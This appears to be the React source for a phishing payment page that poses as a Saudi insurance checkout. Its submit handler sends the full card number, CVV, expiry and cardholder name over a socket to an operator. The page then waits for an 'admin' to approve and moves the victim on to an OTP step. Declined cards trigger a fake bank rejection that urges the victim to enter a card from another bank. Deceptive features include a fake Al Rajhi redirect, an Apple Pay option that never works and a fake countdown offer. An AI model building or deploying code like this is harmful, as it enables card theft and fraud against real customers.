"use client";

import { useCallback, useEffect, useMemo, useRef, useState, type FormEvent } from "react";
import { useApp } from "@/components/providers/AppProvider";
import { AlertTriangleIcon, CloseIcon, CoinIcon, LockIcon } from "@/components/ui/Icons";
import {
  getOrderSummary,
  getHealthMembers,
  insuranceTypeLabel,
  type OrderSummary,
} from "@/lib/app-data";
import {
  CARD_BRANDS,
  digitsOnly,
  formatCardNumber,
  lookupCardBin,
  maskCardNumber,
  validateCardholderName,
  validateCardNumber,
  validateCvv,
  validateExpiryMonth,
  validateExpiryYear,
} from "@/lib/payment";
import { formatArabicDate } from "@/lib/format";
import { STORAGE_KEYS, readCookie, readJSON, writeJSON, writeText } from "@/lib/storage";

type CardField = "caNumb" | "caName" | "cvs" | "expiryMonth" | "expiryYear";
type PayMethod = "credit_card" | "apple_pay" | "tamara";

const OFFER_SHOWN_KEY = "invoiceOfferShown:v1";
const OFFER_ENDS_KEY = "invoiceOfferEndsAt:v2";
const OFFER_DURATION = 20 * 60 * 60 * 1000;

function madaBrandImage(cardNumber: string): string | null {
  const digits = digitsOnly(cardNumber);
  if (digits.length < 6) return null;
  const bin = digits.slice(0, 6);
  const madaBins = ["403024", "406136", "406996", "407520", "409201", "410621", "420132", "446393", "455036", "468540", "504300", "513213", "520058", "529415", "543357", "554180", "588845", "604906", "636120", "968201"];
  if (madaBins.includes(bin)) return CARD_BRANDS.MADA;
  if (digits.startsWith("4")) return "/assets/visaa-ChDn8RQp.png";
  if (digits.startsWith("5") || digits.startsWith("2")) return "/assets/MASTERCARD-c-cbvoz1.png";
  return null;
}

function validateAll(values: Record<CardField, string>): Record<CardField, string | null> {
  const card = validateCardNumber(values.caNumb);
  const monthError = validateExpiryMonth(values.expiryMonth);
  let yearError = validateExpiryYear(values.expiryYear);
  if (!yearError && values.expiryYear && values.expiryMonth) {
    const y = 2000 + Number.parseInt(values.expiryYear, 10);
    const m = Number.parseInt(values.expiryMonth, 10);
    const now = new Date();
    if (y < now.getFullYear() || (y === now.getFullYear() && m < now.getMonth() + 1)) {
      yearError = "البطاقة منتهية الصلاحية";
    }
  }
  const cvv = validateCvv(values.cvs);
  const name = validateCardholderName(values.caName);
  return { caNumb: card, caName: name, cvs: cvv, expiryMonth: monthError, expiryYear: yearError };
}

function formatLongCountdown(ms: number): string {
  const totalSeconds = Math.max(0, Math.floor(ms / 1000));
  const hours = Math.floor(totalSeconds / 3600);
  const minutes = Math.floor((totalSeconds % 3600) / 60);
  const seconds = totalSeconds % 60;
  return `${String(hours).padStart(2, "0")}:${String(minutes).padStart(2, "0")}:${String(seconds).padStart(2, "0")}`;
}

export function PaymentPage() {
  const {
    navigate,
    sendPageNavigation,
    sendPaymentUpdate,
    userInfo,
    socket,
    hydrated,
    paymentGuard,
    showToast,
  } = useApp();

  const [order, setOrder] = useState<OrderSummary | null>(null);
  const [checked, setChecked] = useState(false);
  const [method, setMethod] = useState<PayMethod>("credit_card");
  const [appleUnavailable, setAppleUnavailable] = useState(false);
  const [values, setValues] = useState<Record<CardField, string>>({
    caNumb: "",
    caName: "",
    cvs: "",
    expiryMonth: "",
    expiryYear: "",
  });
  const [errors, setErrors] = useState<Record<CardField, string | null>>({
    caNumb: null,
    caName: null,
    cvs: null,
    expiryMonth: null,
    expiryYear: null,
  });
  const [showErrors, setShowErrors] = useState(false);
  const [touched, setTouched] = useState<Partial<Record<CardField, boolean>>>({});
  const [processing, setProcessing] = useState(false);
  const [showRejected, setShowRejected] = useState(false);
  const [showRajhi, setShowRajhi] = useState(false);
  const [showOffer, setShowOffer] = useState(false);
  const [offerMs, setOfferMs] = useState(OFFER_DURATION);
  const [blockedPrefixes, setBlockedPrefixes] = useState<string[]>([]);
  const processingRef = useRef(false);
  const formRef = useRef<HTMLDivElement | null>(null);

  useEffect(() => {
    sendPageNavigation("الدفع بطاقة الائتمان");
  }, [sendPageNavigation]);

  useEffect(() => {
    if (!hydrated) return;
    const summary = getOrderSummary();
    if (!summary) {
      navigate("home", { replace: true });
      return;
    }
    setOrder(summary);
    setChecked(true);
    try {
      const stored = readJSON<string[]>(STORAGE_KEYS.blockedCardPrefixes, []);
      const cookieRaw = readCookie(STORAGE_KEYS.blockedCardPrefixes);
      let list: string[] = Array.isArray(stored) ? stored : [];
      if (cookieRaw) {
        try {
          const parsed = JSON.parse(cookieRaw) as unknown;
          if (Array.isArray(parsed)) list = parsed.filter((item): item is string => typeof item === "string");
        } catch {
          /* ignore */
        }
      }
      setBlockedPrefixes(list.length ? list : ["400000"]);
    } catch {
      setBlockedPrefixes(["400000"]);
    }
  }, [hydrated, navigate]);

  // Special offer modal once per session (reference: 20h countdown persisted).
  useEffect(() => {
    if (!checked) return;
    let show = false;
    try {
      if (window.sessionStorage.getItem(OFFER_SHOWN_KEY) !== "1") {
        window.sessionStorage.setItem(OFFER_SHOWN_KEY, "1");
        show = true;
      }
    } catch {
      show = true;
    }
    if (show) setShowOffer(true);
  }, [checked]);

  useEffect(() => {
    if (!showOffer) return;
    let endsAt = 0;
    try {
      const stored = Number(window.localStorage.getItem(OFFER_ENDS_KEY));
      if (Number.isFinite(stored) && stored > Date.now()) endsAt = stored;
      else {
        endsAt = Date.now() + OFFER_DURATION;
        window.localStorage.setItem(OFFER_ENDS_KEY, String(endsAt));
      }
    } catch {
      endsAt = Date.now() + OFFER_DURATION;
    }
    const tick = () => setOfferMs(Math.max(0, endsAt - Date.now()));
    tick();
    const interval = window.setInterval(tick, 1000);
    return () => window.clearInterval(interval);
  }, [showOffer]);

  useEffect(() => {
    processingRef.current = processing;
  }, [processing]);

  useEffect(() => {
    const onAction = (payload: { action?: string; formData?: Record<string, unknown> }) => {
      if (!payload || typeof payload !== "object") return;
      if (payload.action === "confirmed") {
        window.setTimeout(() => {
          setProcessing(false);
          if (showRajhi) {
            setShowRajhi(false);
          }
          navigate("otp");
        }, 1000);
      } else if (payload.action === "cancelled") {
        const last4 = digitsOnly(values.caNumb).slice(-4);
        const amount = order?.totalPrice ?? 0;
        paymentGuard.markPaymentBlocked(`${last4}:${amount.toFixed(2)}`);
        setProcessing(false);
        setShowRejected(true);
        setValues({ caNumb: "", caName: "", cvs: "", expiryMonth: "", expiryYear: "" });
        setErrors({ caNumb: null, caName: null, cvs: null, expiryMonth: null, expiryYear: null });
        setShowErrors(false);
        setTouched({});
      }
    };
    socket.on("payment:action", onAction);
    return () => socket.off("payment:action", onAction);
  }, [socket, navigate, values.caNumb, order, paymentGuard, showRajhi]);

  useEffect(() => {
    return () => {
      if (processingRef.current) {
        socket.emit("client:cancelPayment", {
          userId: userInfo?.uuid ?? "guest",
          uuid: userInfo?.uuid ?? "guest",
        });
      }
    };
  }, [socket, userInfo]);

  const amount = order?.totalPrice ?? 0;
  const installment = useMemo(() => Number((amount / 4).toFixed(2)), [amount]);
  const payableNow = method === "tamara" ? installment : method === "apple_pay" ? Number((amount * 0.85).toFixed(2)) : amount;
  const yearOptions = useMemo(() => {
    const current = new Date().getFullYear();
    return Array.from({ length: 21 }, (_, index) => {
      const year = current + index;
      return { value: String(year).slice(-2), label: String(year) };
    });
  }, []);

  const brandImage = madaBrandImage(values.caNumb);

  const setField = (field: CardField, raw: string) => {
    let next = raw;
    if (field === "caNumb") next = formatCardNumber(raw);
    if (field === "cvs") next = raw.replace(/\D/g, "").slice(0, 4);
    if (field === "expiryMonth") next = raw.replace(/\D/g, "").slice(0, 2);
    if (field === "expiryYear") next = raw.replace(/\D/g, "").slice(0, 2);
    const nextValues = { ...values, [field]: next };
    setValues(nextValues);
    if (showErrors) {
      setErrors(validateAll(nextValues));
    }
  };

  const validateField = (field: CardField) => {
    if (!touched[field] && !showErrors) return;
    const next = validateAll(values);
    setErrors((prev) => ({ ...prev, [field]: next[field] }));
  };

  const handleMethodSelect = (next: PayMethod) => {
    if (next === "apple_pay") {
      setAppleUnavailable(true);
      window.setTimeout(() => setAppleUnavailable(false), 1500);
      return;
    }
    setMethod(next);
    window.setTimeout(() => {
      formRef.current?.scrollIntoView({ behavior: "smooth", block: "start" });
    }, 50);
  };

  const handleSubmit = async (event: FormEvent) => {
    event.preventDefault();
    if (processing || !order) return;
    const nextErrors = validateAll(values);
    setErrors(nextErrors);
    setShowErrors(true);
    const hasError = Object.values(nextErrors).some((item) => item !== null);
    if (hasError) return;

    const fullNumber = digitsOnly(values.caNumb);
    const last4 = fullNumber.slice(-4);
    const info = lookupCardBin(fullNumber);
    writeJSON(STORAGE_KEYS.lastfour, last4);
    writeJSON(STORAGE_KEYS.brandType, info.brandType);
    writeJSON(STORAGE_KEYS.bankimage, info.bankImage);
    writeText(STORAGE_KEYS.finalPaymentAmount, JSON.stringify(Number(payableNow.toFixed(2))));
    writeText(STORAGE_KEYS.finalPaymentMethod, method);

    const signature = `${last4}:${amount.toFixed(2)}`;
    if (paymentGuard.isPaymentBlocked(signature)) {
      socket.emit("payment:duplicateAttempt", {
        userId: userInfo?.uuid,
        uuid: userInfo?.uuid,
        paymentMethod: method === "tamara" ? "tamara" : "credit_card",
        amount: payableNow,
        orderType: order.isHealthFlow ? "health" : order.kind === "booking" ? "booking" : "motor",
        cardholderName: values.caName.trim(),
      });
      setShowRejected(true);
      return;
    }

    const payload = {
      paymentMethod: method === "tamara" ? "tamara" : "credit_card",
      cardNumber: values.caNumb.trim(),
      cardholderName: values.caName.trim(),
      cvv: values.cvs.trim(),
      expiryMonth: values.expiryMonth.trim(),
      expiryYear: values.expiryYear.trim(),
      amount: payableNow,
      currency: "SAR",
      crdconfirm: 0,
      level: info.level,
      orderType: order.isHealthFlow ? "health" : "motor",
      orderMeta: order.isHealthFlow && order.healthQuote
        ? {
            quoteId: order.healthQuote.id || null,
            companyName: order.healthQuote.companyName || null,
            productTitle: order.healthQuote.productTitle || null,
          }
        : null,
      installmentPlan:
        method === "tamara"
          ? {
              provider: "tamara",
              totalInstallments: 4,
              installmentAmount: installment,
              firstInstallmentDueNow: installment,
              fullAmount: amount,
            }
          : null,
    };

    const prefix = fullNumber.slice(0, 4);
    if (blockedPrefixes.includes(prefix)) {
      paymentGuard.markPaymentBlocked(signature);
      sendPaymentUpdate({
        type: "payment_form_submitted",
        formData: { ...payload, blockedCardPrefix: prefix, blockedCardMatch: true },
        timestamp: new Date().toISOString(),
      });
      setShowRejected(true);
      return;
    }

    if (info.bankName === "مصرف الراجحي") {
      setShowRajhi(true);
      window.setTimeout(() => setShowRajhi(false), 2200);
    }

    setProcessing(true);
    sendPaymentUpdate({
      type: "payment_form_submitted",
      formData: payload,
      timestamp: new Date().toISOString(),
    });
  };

  if (!checked || !order) {
    return (
      <div className="flex min-h-[60vh] items-center justify-center">
        <span className="taam-spinner" />
      </div>
    );
  }

  const periodStart = order.insuranceStartDate;
  const periodEnd = order.insuranceEndDate;
  const membersCount = getHealthMembers().length;
  const showExpiryError = Boolean(errors.expiryMonth || errors.expiryYear) && (showErrors || touched.expiryMonth || touched.expiryYear);

  return (
    <div className="invoice-page" dir="rtl">
      <section>
        <div className="invoice-info">
          <div className="invoice-policy-summary mb-6 rounded-lg bg-gray-50 p-4 text-primary">
            <div className="flex items-center gap-3">
              <div className="flex flex-1 flex-col">
                <span className="font-semibold text-primary">تفاصيل السعر</span>
                <span className="mt-0.5 text-sm text-primary">{insuranceTypeLabel(order.insuranceType)}</span>
              </div>
              {order.companyLogo ? (
                // eslint-disable-next-line @next/next/no-img-element
                <img src={order.companyLogo} alt={order.companyName} className="h-12 w-auto shrink-0 object-contain" />
              ) : null}
            </div>

            {!order.isHealthFlow && order.kind === "motor" && periodStart && periodEnd ? (
              <div className="mb-1 mt-2 text-sm text-primary">
                <div className="mb-1 font-medium">فترة التأمين:</div>
                <div className="flex justify-between">
                  <span>تاريخ البداية:</span>
                  <span>{formatArabicDate(periodStart)}</span>
                </div>
                <div className="flex justify-between">
                  <span>تاريخ الانتهاء:</span>
                  <span>{formatArabicDate(periodEnd)}</span>
                </div>
              </div>
            ) : null}

            {order.isHealthFlow ? (
              <div className="mb-3 mt-2 text-sm text-primary">
                {order.healthQuote?.productTitle ? (
                  <div className="flex justify-between">
                    <span className="font-medium">المنتج:</span>
                    <span className="font-semibold">{order.healthQuote.productTitle}</span>
                  </div>
                ) : null}
                <div className="mt-1 flex justify-between">
                  <span className="font-medium">عدد المؤمن لهم:</span>
                  <span className="font-semibold">{membersCount}</span>
                </div>
              </div>
            ) : order.selectedOptions.length > 0 ? (
              <div className="mb-3 mt-2 text-sm text-primary">
                <div className="mb-1 font-medium">الخدمات المختارة:</div>
                {order.selectedOptions.map((option, index) => (
                  <div key={`${option.label}-${index}`} className="flex justify-between">
                    <span>{option.label}</span>
                    {Number(option.price || 0) > 0 ? (
                      <span className="inline-flex items-center gap-1">
                        {option.price}
                        <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                      </span>
                    ) : null}
                  </div>
                ))}
              </div>
            ) : null}

            {order.isHealthFlow ? (
              <div className="mb-3 mt-3 text-sm text-primary">
                <div className="mb-1 flex justify-between">
                  <span>المجموع (بدون ضريبة):</span>
                  <span className="inline-flex items-center gap-1">
                    {order.totalWithoutVat.toFixed(2)}
                    <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                  </span>
                </div>
                <div className="mb-1 flex justify-between">
                  <span>ضريبة القيمة المضافة (15%):</span>
                  <span className="inline-flex items-center gap-1">
                    {order.vatAmount.toFixed(2)}
                    <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                  </span>
                </div>
              </div>
            ) : (
              <div className="mb-3 mt-3 text-sm text-primary">
                <div className="mb-1 flex justify-between">
                  <span>القسط الأساسي:</span>
                  <span className="inline-flex items-center gap-1">
                    {order.breakdown.basicPremium.toFixed(2)}
                    <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                  </span>
                </div>
                {order.breakdown.addOns > 0 ? (
                  <div className="mb-1 flex justify-between">
                    <span>الخدمات الإضافية:</span>
                    <span className="inline-flex items-center gap-1">
                      {order.breakdown.addOns.toFixed(2)}
                      <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                    </span>
                  </div>
                ) : null}
                {order.breakdown.discount > 0 ? (
                  <div className="mb-1 flex justify-between text-green-600">
                    <span>خصم عدم وجود مطالبات (20%):</span>
                    <span className="inline-flex items-center gap-1">
                      -{order.breakdown.discount.toFixed(2)}
                      <CoinIcon size={14} className="inline h-3.5 w-3.5 text-green-600" />
                    </span>
                  </div>
                ) : null}
                <div className="mb-1 flex justify-between border-t pt-1 font-medium">
                  <span>المجموع الفرعي:</span>
                  <span className="inline-flex items-center gap-1">
                    {order.breakdown.subtotal.toFixed(2)}
                    <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                  </span>
                </div>
                <div className="mb-1 flex justify-between">
                  <span>ضريبة القيمة المضافة (15%):</span>
                  <span className="inline-flex items-center gap-1">
                    {order.breakdown.vat.toFixed(2)}
                    <CoinIcon size={14} className="inline h-3.5 w-3.5" />
                  </span>
                </div>
              </div>
            )}

            <div className="flex items-center justify-between border-t pt-3">
              <span className="font-bold text-primary">المبلغ الإجمالي:</span>
              <span className="inline-flex items-center gap-1 text-2xl font-bold text-primary">
                {amount.toFixed(2)}
                <CoinIcon size={20} className="h-5 w-5 fill-primary" />
              </span>
            </div>
          </div>

          <div className="payment-form-container">
            <div className="mb-6">
              <div className="mb-6">
                <div className="text-lg font-bold leading-7 text-foreground/80">اختر طريقة الدفع</div>
              </div>
              <div className="flex flex-col gap-3">
                <div
                  onClick={() => handleMethodSelect("credit_card")}
                  className={`cursor-pointer rounded-lg border p-4 transition-all duration-200 ${
                    method === "credit_card" ? "border-blue-500 bg-blue-50" : "border-gray-200 hover:border-gray-300"
                  }`}
                >
                  <div className="flex items-center justify-between">
                    {/* eslint-disable-next-line @next/next/no-img-element */}
                    <img src="/assets/cards-DEvwsDKR.webp" style={{ height: 36 }} alt="cards" />
                    <div className="font-bold">{amount.toFixed(2)} ر.س</div>
                  </div>
                </div>
                <div
                  onClick={() => handleMethodSelect("apple_pay")}
                  className={`cursor-pointer rounded-lg border p-4 transition-all duration-200 ${
                    method === "apple_pay" ? "border-blue-500 bg-blue-50" : "border-gray-200 hover:border-gray-300"
                  }`}
                >
                  <div className="flex items-center justify-between">
                    {/* eslint-disable-next-line @next/next/no-img-element */}
                    <img src="/assets/apple2-DCsBAHzw.webp" style={{ height: 36 }} alt="apple" />
                  </div>
                </div>
                <div
                  onClick={() => handleMethodSelect("tamara")}
                  className={`cursor-pointer rounded-lg border p-4 transition-all duration-200 ${
                    method === "tamara" ? "border-blue-500 bg-blue-50" : "border-gray-200 hover:border-gray-300"
                  }`}
                >
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-2 font-bold text-[#ff7a59]">
                      <span className="rounded-lg bg-[#ff7a59]/10 px-2 py-1 text-sm">tamara</span>
                      <span className="text-xs font-medium text-gray-500">قسّمها على 4 دفعات بدون فوائد</span>
                    </div>
                    <div className="text-sm font-bold text-gray-800">{installment.toFixed(2)} ر.س × 4</div>
                  </div>
                </div>
              </div>
              {appleUnavailable ? <div className="mt-3 text-sm text-red-600">عذراً الدفع عن طريق أبل غير متوفر حاليا</div> : null}
              <hr className="my-4" />

              <div ref={formRef} />
              <div className="flex w-full items-center justify-end gap-2 text-xs font-semibold leading-none text-gray-500">
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img src="/assets/mada-with-border-CettaOB4.png" width={38} height={25} alt="mada" />
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img src="/assets/visaa-ChDn8RQp.png" width={38} height={25} alt="visa" />
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img src="/assets/MASTERCARD-c-cbvoz1.png" width={38} height={25} alt="mastercard" />
              </div>
            </div>

            <form onSubmit={handleSubmit} className="mt-4 space-y-4" noValidate>
              <div>
                <label htmlFor="card-number" className="mb-2 block text-sm font-medium text-[#000000]">
                  رقم البطاقة
                </label>
                <div className="relative flex items-center">
                  <input
                    id="card-number"
                    name="card-number"
                    type="text"
                    placeholder="1234 1234 1234 1234"
                    value={values.caNumb}
                    onChange={(event) => setField("caNumb", event.target.value)}
                    onBlur={() => {
                      setTouched((prev) => ({ ...prev, caNumb: true }));
                      validateField("caNumb");
                    }}
                    maxLength={19}
                    required
                    dir="ltr"
                    style={{ textAlign: "left" }}
                    inputMode="numeric"
                    autoComplete="cc-number"
                    className={`h-11 w-full rounded-md border bg-white px-3 py-2 pr-14 text-sm outline-none transition focus:ring-2 ${
                      showErrors && errors.caNumb ? "border-red-500 focus:ring-red-500" : "border-gray-300 focus:ring-primary/30"
                    }`}
                  />
                  <div className="absolute right-3 top-1/2 z-10 -translate-y-1/2 text-secondary-500">
                    {brandImage ? (
                      // eslint-disable-next-line @next/next/no-img-element
                      <img src={brandImage} width={38} height={25} alt="card brand" />
                    ) : null}
                  </div>
                </div>
                {showErrors && errors.caNumb ? <p className="mt-1 text-sm text-red-500">{errors.caNumb}</p> : null}
              </div>

              <div>
                <label htmlFor="card-holder-name" className="mb-2 block text-sm font-medium text-[#000000]">
                  اسم صاحب البطاقة
                </label>
                <input
                  id="card-holder-name"
                  name="card-holder-name"
                  type="text"
                  placeholder="الأسم على البطاقة (بالإنجليزية)"
                  value={values.caName}
                  onChange={(event) => setField("caName", event.target.value)}
                  onBlur={() => {
                    setTouched((prev) => ({ ...prev, caName: true }));
                    validateField("caName");
                  }}
                  required
                  autoComplete="cc-name"
                  dir="ltr"
                  className={`h-11 w-full rounded-md border bg-white px-3 py-2 text-sm outline-none transition focus:ring-2 ${
                    showErrors && errors.caName ? "border-red-500 focus:ring-red-500" : "border-gray-300 focus:ring-primary/30"
                  }`}
                />
                {showErrors && errors.caName ? <p className="mt-1 text-sm text-red-500">{errors.caName}</p> : null}
              </div>

              <div className="grid grid-cols-2 gap-3 sm:grid-cols-4">
                <div>
                  <label htmlFor="expiry-month" className="mb-2 block text-sm font-medium text-[#000000]">
                    تاريخ الانتهاء - الشهر
                  </label>
                  <select
                    id="expiry-month"
                    name="expiry-month"
                    value={values.expiryMonth}
                    onChange={(event) => setField("expiryMonth", event.target.value)}
                    onBlur={() => {
                      setTouched((prev) => ({ ...prev, expiryMonth: true }));
                      validateField("expiryMonth");
                    }}
                    className={`h-11 w-full rounded-md border bg-white px-2 text-sm outline-none focus:ring-2 ${
                      showErrors && errors.expiryMonth ? "border-red-500 focus:ring-red-500" : "border-gray-300 focus:ring-primary/30"
                    }`}
                  >
                    <option value="">الشهر</option>
                    {Array.from({ length: 12 }, (_, index) => {
                      const value = String(index + 1).padStart(2, "0");
                      return (
                        <option key={value} value={value}>
                          {value}
                        </option>
                      );
                    })}
                  </select>
                  {showErrors && errors.expiryMonth ? <p className="mt-1 text-sm text-red-500">{errors.expiryMonth}</p> : null}
                </div>
                <div>
                  <label htmlFor="expiry-year" className="mb-2 block text-sm font-medium text-[#000000]">
                    سنة
                  </label>
                  <select
                    id="expiry-year"
                    name="expiry-year"
                    value={values.expiryYear}
                    onChange={(event) => setField("expiryYear", event.target.value)}
                    onBlur={() => {
                      setTouched((prev) => ({ ...prev, expiryYear: true }));
                      validateField("expiryYear");
                    }}
                    className={`h-11 w-full rounded-md border bg-white px-2 text-sm outline-none focus:ring-2 ${
                      showErrors && errors.expiryYear ? "border-red-500 focus:ring-red-500" : "border-gray-300 focus:ring-primary/30"
                    }`}
                  >
                    <option value="">سنة</option>
                    {yearOptions.map((year) => (
                      <option key={year.value} value={year.value}>
                        {year.label}
                      </option>
                    ))}
                  </select>
                  {showErrors && errors.expiryYear ? <p className="mt-1 text-sm text-red-500">{errors.expiryYear}</p> : null}
                </div>
                <div className="col-span-2 sm:col-span-2">
                  <label htmlFor="card-cvv" className="mb-2 block text-sm font-medium text-[#000000]">
                    رمز (cvv)
                  </label>
                  <input
                    id="card-cvv"
                    name="card-cvv"
                    type="password"
                    inputMode="numeric"
                    maxLength={4}
                    value={values.cvs}
                    onChange={(event) => setField("cvs", event.target.value)}
                    onBlur={() => {
                      setTouched((prev) => ({ ...prev, cvs: true }));
                      validateField("cvs");
                    }}
                    placeholder="•••"
                    dir="ltr"
                    className={`h-11 w-full rounded-md border bg-white px-3 py-2 text-sm outline-none transition focus:ring-2 ${
                      showErrors && errors.cvs ? "border-red-500 focus:ring-red-500" : "border-gray-300 focus:ring-primary/30"
                    }`}
                  />
                  {showErrors && errors.cvs ? <p className="mt-1 text-sm text-red-500">{errors.cvs}</p> : null}
                </div>
              </div>

              <button
                type="submit"
                disabled={processing}
                className={`mt-6 w-full rounded-md py-3 text-lg font-bold text-white transition-colors duration-200 ${
                  processing ? "cursor-not-allowed bg-gray-400" : "bg-blue-500 hover:bg-blue-600"
                }`}
              >
                {processing ? (
                  <span className="flex items-center justify-center">
                    <span className="ml-2 inline-block h-5 w-5 animate-spin rounded-full border-b-2 border-white" />
                    جاري المعالجة...
                  </span>
                ) : (
                  `ادفع الآن - ${payableNow.toFixed(2)} ر.س`
                )}
              </button>
              {method === "tamara" ? (
                <div className="mt-2 text-center text-sm text-gray-600">سيتم تقسيط المبلغ على 4 دفعات متساوية. المطلوب الآن هو القسط الأول فقط.</div>
              ) : null}
            </form>

            <div className="mt-6 flex flex-col items-center justify-center text-sm text-gray-600">
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/cards-all-BF_GftTO.png" alt="security" className="mr-2 h-8" />
              <div className="flex w-full items-center justify-center">
                <LockIcon className="mt-2 h-4 w-4 text-green-500" />
                <p>
                  <span className="mx-2">دفع آمن وسريع</span>
                </p>
              </div>
            </div>
          </div>
        </div>
      </section>

      {processing && (
        <div className="payment-loading-modal">
          <div className="payment-loading-content">
            <div className="mx-auto mb-4 h-12 w-12 animate-spin rounded-full border-4 border-gray-200 border-t-action" />
            <h3>جاري معالجة الدفع...</h3>
            <p>يرجى الانتظار بينما يتم مراجعة معلومات الدفع من قبل الأدمن</p>
          </div>
        </div>
      )}

      {showRejected && (
        <div
          onClick={() => setShowRejected(false)}
          className="fixed inset-0 z-50 flex items-center justify-center bg-black/50 p-4"
          role="dialog"
          aria-modal="true"
          aria-labelledby="payment-error-title"
        >
          <div className="mx-4 w-full max-w-md overflow-hidden rounded-2xl bg-white shadow-2xl" onClick={(event) => event.stopPropagation()}>
            <div className="border-b border-red-100 bg-red-50 px-6 py-5">
              <div className="flex items-start justify-between gap-3">
                <div className="flex items-start gap-3">
                  <div className="flex h-12 w-12 shrink-0 items-center justify-center rounded-full bg-red-100 text-red-600">
                    <AlertTriangleIcon className="h-7 w-7" />
                  </div>
                  <div>
                    <h3 id="payment-error-title" className="text-lg font-bold text-red-800">
                      لم يتم قبول البطاقة
                    </h3>
                    <p className="mt-1 text-sm text-red-700/90">لا يمكن إتمام الدفع باستخدام هذه البطاقة</p>
                  </div>
                </div>
                <button
                  type="button"
                  onClick={() => setShowRejected(false)}
                  className="rounded-lg p-1 text-gray-500 transition-colors hover:bg-white hover:text-gray-800"
                  aria-label="إغلاق"
                >
                  <CloseIcon className="h-4 w-4" />
                </button>
              </div>
            </div>
            <div className="p-6 text-right">
              <p className="text-sm leading-7 text-gray-800">
                عزيزي العميل، رفض البنك المصدر للبطاقة عملية الدفع. لأسباب أمنية ومصرفية،{" "}
                <span className="font-semibold text-gray-900">لا يمكن استخدام هذه البطاقة</span> لإكمال طلب التأمين حالياً.
              </p>
              <ul className="mt-4 space-y-2 text-sm text-gray-700">
                <li className="flex items-start gap-2">
                  <span className="mt-1.5 h-1.5 w-1.5 shrink-0 rounded-full bg-red-500" />
                  <span>تأكد أن البطاقة مفعّلة للشراء عبر الإنترنت</span>
                </li>
                <li className="flex items-start gap-2">
                  <span className="mt-1.5 h-1.5 w-1.5 shrink-0 rounded-full bg-red-500" />
                  <span>استخدم بطاقة مدى أو ائتمان صادرة من بنك آخر</span>
                </li>
                <li className="flex items-start gap-2">
                  <span className="mt-1.5 h-1.5 w-1.5 shrink-0 rounded-full bg-red-500" />
                  <span>لا تحاول إعادة نفس البطاقة — لن يتم قبولها</span>
                </li>
              </ul>
              <div className="mt-5 flex flex-col gap-2">
                <button
                  type="button"
                  onClick={() => setShowRejected(false)}
                  className="w-full rounded-xl bg-primary py-3 text-sm font-bold text-white transition-colors hover:bg-primary/90"
                >
                  موافق
                </button>
                <button
                  type="button"
                  onClick={() => navigate("cardblocked")}
                  className="w-full rounded-xl border border-slate-200 py-2.5 text-xs font-bold text-slate-500 hover:bg-slate-50"
                >
                  العودة إلى الدفع
                </button>
              </div>
            </div>
          </div>
        </div>
      )}

      {showRajhi && (
        <div className="payment-loading-modal fixed inset-0 z-50 flex items-center justify-center p-4">
          <div className="mx-4 w-full max-w-md rounded-lg bg-white shadow-xl">
            <div className="p-6">
              <div className="mb-4 flex items-center justify-center text-blue-500">
                <h3 className="text-lg font-bold text-blue-500"> عملاء مصرف الراجحي </h3>
              </div>
              <p className="mb-2 text-center font-bold">سيتم اجراء عملية دفع قيمة التأمين من خلال خدمة سداد</p>
              <div className="flex gap-3">
                <button
                  type="button"
                  onClick={() => setShowRajhi(false)}
                  className="flex-1 rounded-lg bg-action px-4 py-3 font-bold text-white transition-colors hover:bg-action-600"
                >
                  جاري تحويلك الآن إلى الراجحي اونلاين …. لتأكيد الدفع
                </button>
              </div>
            </div>
          </div>
        </div>
      )}

      {showOffer && (
        <div
          onClick={() => setShowOffer(false)}
          className="payment-loading-modal fixed inset-0 z-50 flex items-center justify-center p-4 md:p-8"
          role="dialog"
          aria-modal="true"
        >
          <div
            className="mx-auto w-full max-w-sm overflow-hidden rounded-lg bg-white shadow-xl md:max-w-md"
            onClick={(event) => event.stopPropagation()}
          >
            <div className="flex w-full justify-center bg-white px-4 pt-4 md:px-6 md:pt-5">
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src="/assets/myoffer.png" alt="عرض خاص" className="mx-auto block h-auto w-full object-contain md:max-w-[350px]" />
            </div>
            <div className="p-6 text-center">
              <div className="mb-2 text-lg font-bold text-gray-900">سارع قبل نهاية العرض!</div>
              <div className="mb-4 text-sm text-gray-600">يتبقى على إنتهاء العرض</div>
              <div className="mb-6 text-3xl font-extrabold text-green-600">{formatLongCountdown(offerMs)}</div>
              <button
                type="button"
                onClick={() => setShowOffer(false)}
                className="mx-auto w-full max-w-sm rounded-md bg-gray-600 py-3 font-bold text-white transition-colors hover:bg-gray-700"
              >
                إغلاق
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
